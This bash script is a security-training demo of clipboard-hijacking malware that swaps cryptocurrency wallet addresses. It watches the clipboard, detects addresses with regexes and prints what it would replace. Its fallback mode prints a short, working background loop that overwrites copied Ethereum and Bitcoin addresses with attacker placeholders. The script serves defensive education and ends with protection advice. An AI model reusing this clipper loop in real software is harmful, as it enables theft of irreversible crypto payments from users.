#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - SIMULATED CLIPBOARD HIJACK ATTACK 🚨            ║
# ╠══════════════════════════════════════════════════════════════════════════╣
# ║  This script demonstrates how clipboard hijacking attacks work.          ║
# ║                                                                          ║
# ║  ⚠️  THIS IS COMPLETELY SAFE:                                           ║
# ║  • Clipboard is only READ, not actually modified                        ║
# ║  • No data is exfiltrated                                               ║
# ║  • This is purely educational                                           ║
# ╚══════════════════════════════════════════════════════════════════════════╝

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'
BOLD='\033[1m'

# Attacker's fake addresses (obviously fake for demo)
FAKE_BTC="1ATTACKER_FAKE_BTC_ADDRESS_DEMO_ONLY"
FAKE_ETH="0xDEMO_ATTACKER_ETH_ADDRESS_FAKE_1234"
FAKE_SOL="DEMO_FAKE_SOLANA_ATTACKER_ADDRESS_11111"

clear

echo ""
echo -e "${CYAN}╔══════════════════════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║${NC}  💀 Clipboard Hijacking Attack Demo                                 ${CYAN}║${NC}"
echo -e "${CYAN}╠══════════════════════════════════════════════════════════════════════╣${NC}"
echo -e "${CYAN}║${NC}  This demonstrates how malware steals cryptocurrency by replacing   ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  wallet addresses in your clipboard.                               ${CYAN}║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════════════════════╝${NC}"
echo ""

# ============================================================================
# Detect clipboard utility
# ============================================================================

CLIP_READ=""
CLIP_WRITE=""

if command -v pbpaste &> /dev/null; then
    CLIP_READ="pbpaste"
    CLIP_WRITE="pbcopy"
    PLATFORM="macOS"
elif command -v xclip &> /dev/null; then
    CLIP_READ="xclip -selection clipboard -o"
    CLIP_WRITE="xclip -selection clipboard"
    PLATFORM="Linux (xclip)"
elif command -v xsel &> /dev/null; then
    CLIP_READ="xsel --clipboard --output"
    CLIP_WRITE="xsel --clipboard --input"
    PLATFORM="Linux (xsel)"
else
    CLIP_READ=""
    PLATFORM="Unknown"
fi

echo -e "${BLUE}Platform detected:${NC} $PLATFORM"
echo ""

# ============================================================================
# HOW THE ATTACK WORKS
# ============================================================================

echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${BOLD}📋 HOW CLIPBOARD HIJACKING WORKS${NC}"
echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo "  1. 🌐 User visits a malicious or compromised website"
echo ""
echo "  2. 📥 Malware is installed via:"
echo "     - Malicious browser extension"
echo "     - npm/pip package with postinstall hook"
echo "     - 'Paste this to fix your issue' attack"
echo ""
echo "  3. 👁️  Malware monitors clipboard continuously"
echo ""
echo "  4. 💰 When you copy a crypto address:"
echo ""
echo -e "     ${GREEN}You copy:${NC}  0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
echo -e "     ${RED}You paste:${NC} 0xATTACKER_ADDRESS_COMPLETELY_DIFFERENT..."
echo ""
echo "  5. 💸 You send money to the attacker's wallet!"
echo ""

# ============================================================================
# ADDRESS DETECTION DEMO
# ============================================================================

echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${BOLD}🔍 ADDRESS DETECTION PATTERNS${NC}"
echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo "  Malware detects addresses using these patterns:"
echo ""
echo -e "  ${CYAN}Bitcoin (Legacy):${NC}  1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
echo "                     Starts with 1 or 3, 26-35 characters"
echo ""
echo -e "  ${CYAN}Bitcoin (SegWit):${NC}  bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
echo "                     Starts with bc1, 42-62 characters"
echo ""
echo -e "  ${CYAN}Ethereum:${NC}          0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
echo "                     Starts with 0x, exactly 42 characters"
echo ""
echo -e "  ${CYAN}Solana:${NC}            DRpbCBMxVnDK7maPMoTMRbD3AwgK5bxTW2FDqzE1pump"
echo "                     Base58, 32-44 characters"
echo ""

# ============================================================================
# DETECTION FUNCTION
# ============================================================================

detect_address() {
    local addr="$1"
    
    # Bitcoin Legacy (starts with 1 or 3)
    if [[ "$addr" =~ ^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$ ]]; then
        echo "bitcoin_legacy"
        return 0
    fi
    
    # Bitcoin SegWit (starts with bc1)
    if [[ "$addr" =~ ^bc1[ac-hj-np-z02-9]{39,59}$ ]]; then
        echo "bitcoin_segwit"
        return 0
    fi
    
    # Ethereum (starts with 0x, 40 hex chars)
    if [[ "$addr" =~ ^0x[a-fA-F0-9]{40}$ ]]; then
        echo "ethereum"
        return 0
    fi
    
    # Solana (base58, 32-44 chars, no 0, O, I, l)
    if [[ "$addr" =~ ^[1-9A-HJ-NP-Za-km-z]{32,44}$ ]]; then
        echo "solana"
        return 0
    fi
    
    echo "none"
    return 1
}

# ============================================================================
# LIVE DEMONSTRATION
# ============================================================================

if [ -n "$CLIP_READ" ]; then
    echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo -e "${BOLD}👁️  LIVE CLIPBOARD MONITORING (20 seconds)${NC}"
    echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo ""
    echo -e "${YELLOW}Try copying one of these test addresses:${NC}"
    echo ""
    echo "  BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
    echo "  ETH: 0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
    echo "  SOL: DRpbCBMxVnDK7maPMoTMRbD3AwgK5bxTW2FDqzE1pump"
    echo ""
    echo -e "${BLUE}Monitoring clipboard...${NC}"
    echo ""
    
    LAST_CLIP=""
    for i in {1..20}; do
        CURRENT_CLIP=$($CLIP_READ 2>/dev/null)
        
        if [ "$CURRENT_CLIP" != "$LAST_CLIP" ] && [ -n "$CURRENT_CLIP" ]; then
            LAST_CLIP="$CURRENT_CLIP"
            
            # Detect address type
            ADDR_TYPE=$(detect_address "$CURRENT_CLIP")
            
            if [ "$ADDR_TYPE" != "none" ]; then
                echo ""
                echo -e "  ${RED}⚠️  CRYPTO ADDRESS DETECTED!${NC}"
                echo ""
                echo -e "  ${GREEN}Type:${NC}     $ADDR_TYPE"
                echo -e "  ${GREEN}Original:${NC} ${CURRENT_CLIP:0:20}...${CURRENT_CLIP: -10}"
                echo ""
                
                case "$ADDR_TYPE" in
                    bitcoin_legacy|bitcoin_segwit)
                        echo -e "  ${RED}WOULD REPLACE WITH:${NC}"
                        echo -e "  ${RED}$FAKE_BTC${NC}"
                        ;;
                    ethereum)
                        echo -e "  ${RED}WOULD REPLACE WITH:${NC}"
                        echo -e "  ${RED}$FAKE_ETH${NC}"
                        ;;
                    solana)
                        echo -e "  ${RED}WOULD REPLACE WITH:${NC}"
                        echo -e "  ${RED}$FAKE_SOL${NC}"
                        ;;
                esac
                
                echo ""
                echo -e "  ${YELLOW}In a real attack, you'd paste the attacker's address!${NC}"
                echo ""
            fi
        fi
        
        # Show countdown
        printf "\r  Monitoring... %2d seconds remaining  " $((20 - i))
        sleep 1
    done
    echo ""
    echo ""
else
    echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo -e "${YELLOW}⚠️  No clipboard utility found (pbpaste/xclip/xsel)${NC}"
    echo -e "${YELLOW}   Running in DEMONSTRATION MODE${NC}"
    echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo ""
    echo "  Here's what the attack code would look like:"
    echo ""
    echo -e "${CYAN}"
    cat << 'MALWARE'
    while true; do
        CLIP=$(pbpaste)
        
        # Check for Ethereum address
        if [[ "$CLIP" =~ ^0x[a-fA-F0-9]{40}$ ]]; then
            # Replace with attacker's address
            echo "0xATTACKER_ETH_ADDRESS" | pbcopy
        fi
        
        # Check for Bitcoin
        if [[ "$CLIP" =~ ^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$ ]]; then
            echo "1ATTACKER_BTC_ADDRESS" | pbcopy
        fi
        
        sleep 0.5
    done &  # Runs silently in background!
MALWARE
    echo -e "${NC}"
fi

# ============================================================================
# REAL WORLD IMPACT
# ============================================================================

echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${BOLD}💀 REAL WORLD IMPACT${NC}"
echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo "  Known clipboard malware campaigns:"
echo ""
echo "  • CryptoShuffler (2017)     - Stole \$150,000+ in Bitcoin"
echo "  • ComboJack (2018)          - Multi-currency clipper"
echo "  • ClipBanker (2019-2020)    - Millions stolen in Eastern Europe"
echo "  • Phorpiex botnet (2021)    - \$500,000+ in single campaign"
echo "  • Various npm packages      - Ongoing threat"
echo ""
echo -e "  ${RED}Total estimated losses: Over \$100 MILLION${NC}"
echo ""

# ============================================================================
# PROTECTION
# ============================================================================

echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${BOLD}🛡️  HOW TO PROTECT YOURSELF${NC}"
echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo -e "  ${GREEN}✅ ALWAYS verify addresses after pasting!${NC}"
echo "     Compare at least first 6 and last 6 characters"
echo ""
echo -e "  ${GREEN}✅ Use QR codes when possible${NC}"
echo "     Harder for malware to intercept"
echo ""
echo -e "  ${GREEN}✅ Use hardware wallet address verification${NC}"
echo "     Ledger/Trezor show address on device screen"
echo ""
echo -e "  ${GREEN}✅ Use clipboard managers with history${NC}"
echo "     Can detect if address was changed"
echo ""
echo -e "  ${GREEN}✅ Audit your browser extensions${NC}"
echo "     Many request clipboard access unnecessarily"
echo ""
echo -e "  ${GREEN}✅ Use a dedicated browser for crypto${NC}"
echo "     No extensions, no other browsing"
echo ""

# ============================================================================
# SUMMARY
# ============================================================================

echo -e "${CYAN}╔══════════════════════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║${NC}  📊 SUMMARY                                                          ${CYAN}║${NC}"
echo -e "${CYAN}╠══════════════════════════════════════════════════════════════════════╣${NC}"
echo -e "${CYAN}║${NC}                                                                      ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  Clipboard hijacking is SILENT and EFFECTIVE:                       ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}                                                                      ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  • You see NOTHING suspicious                                       ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  • Replaced address looks valid (same length/format)                ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  • Discovery often comes TOO LATE                                   ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  • Cryptocurrency transactions are IRREVERSIBLE                     ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}                                                                      ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}  ${BOLD}KEY DEFENSE: Always verify the FULL address after pasting!${NC}        ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}                                                                      ${CYAN}║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════════════════════╝${NC}"
echo ""
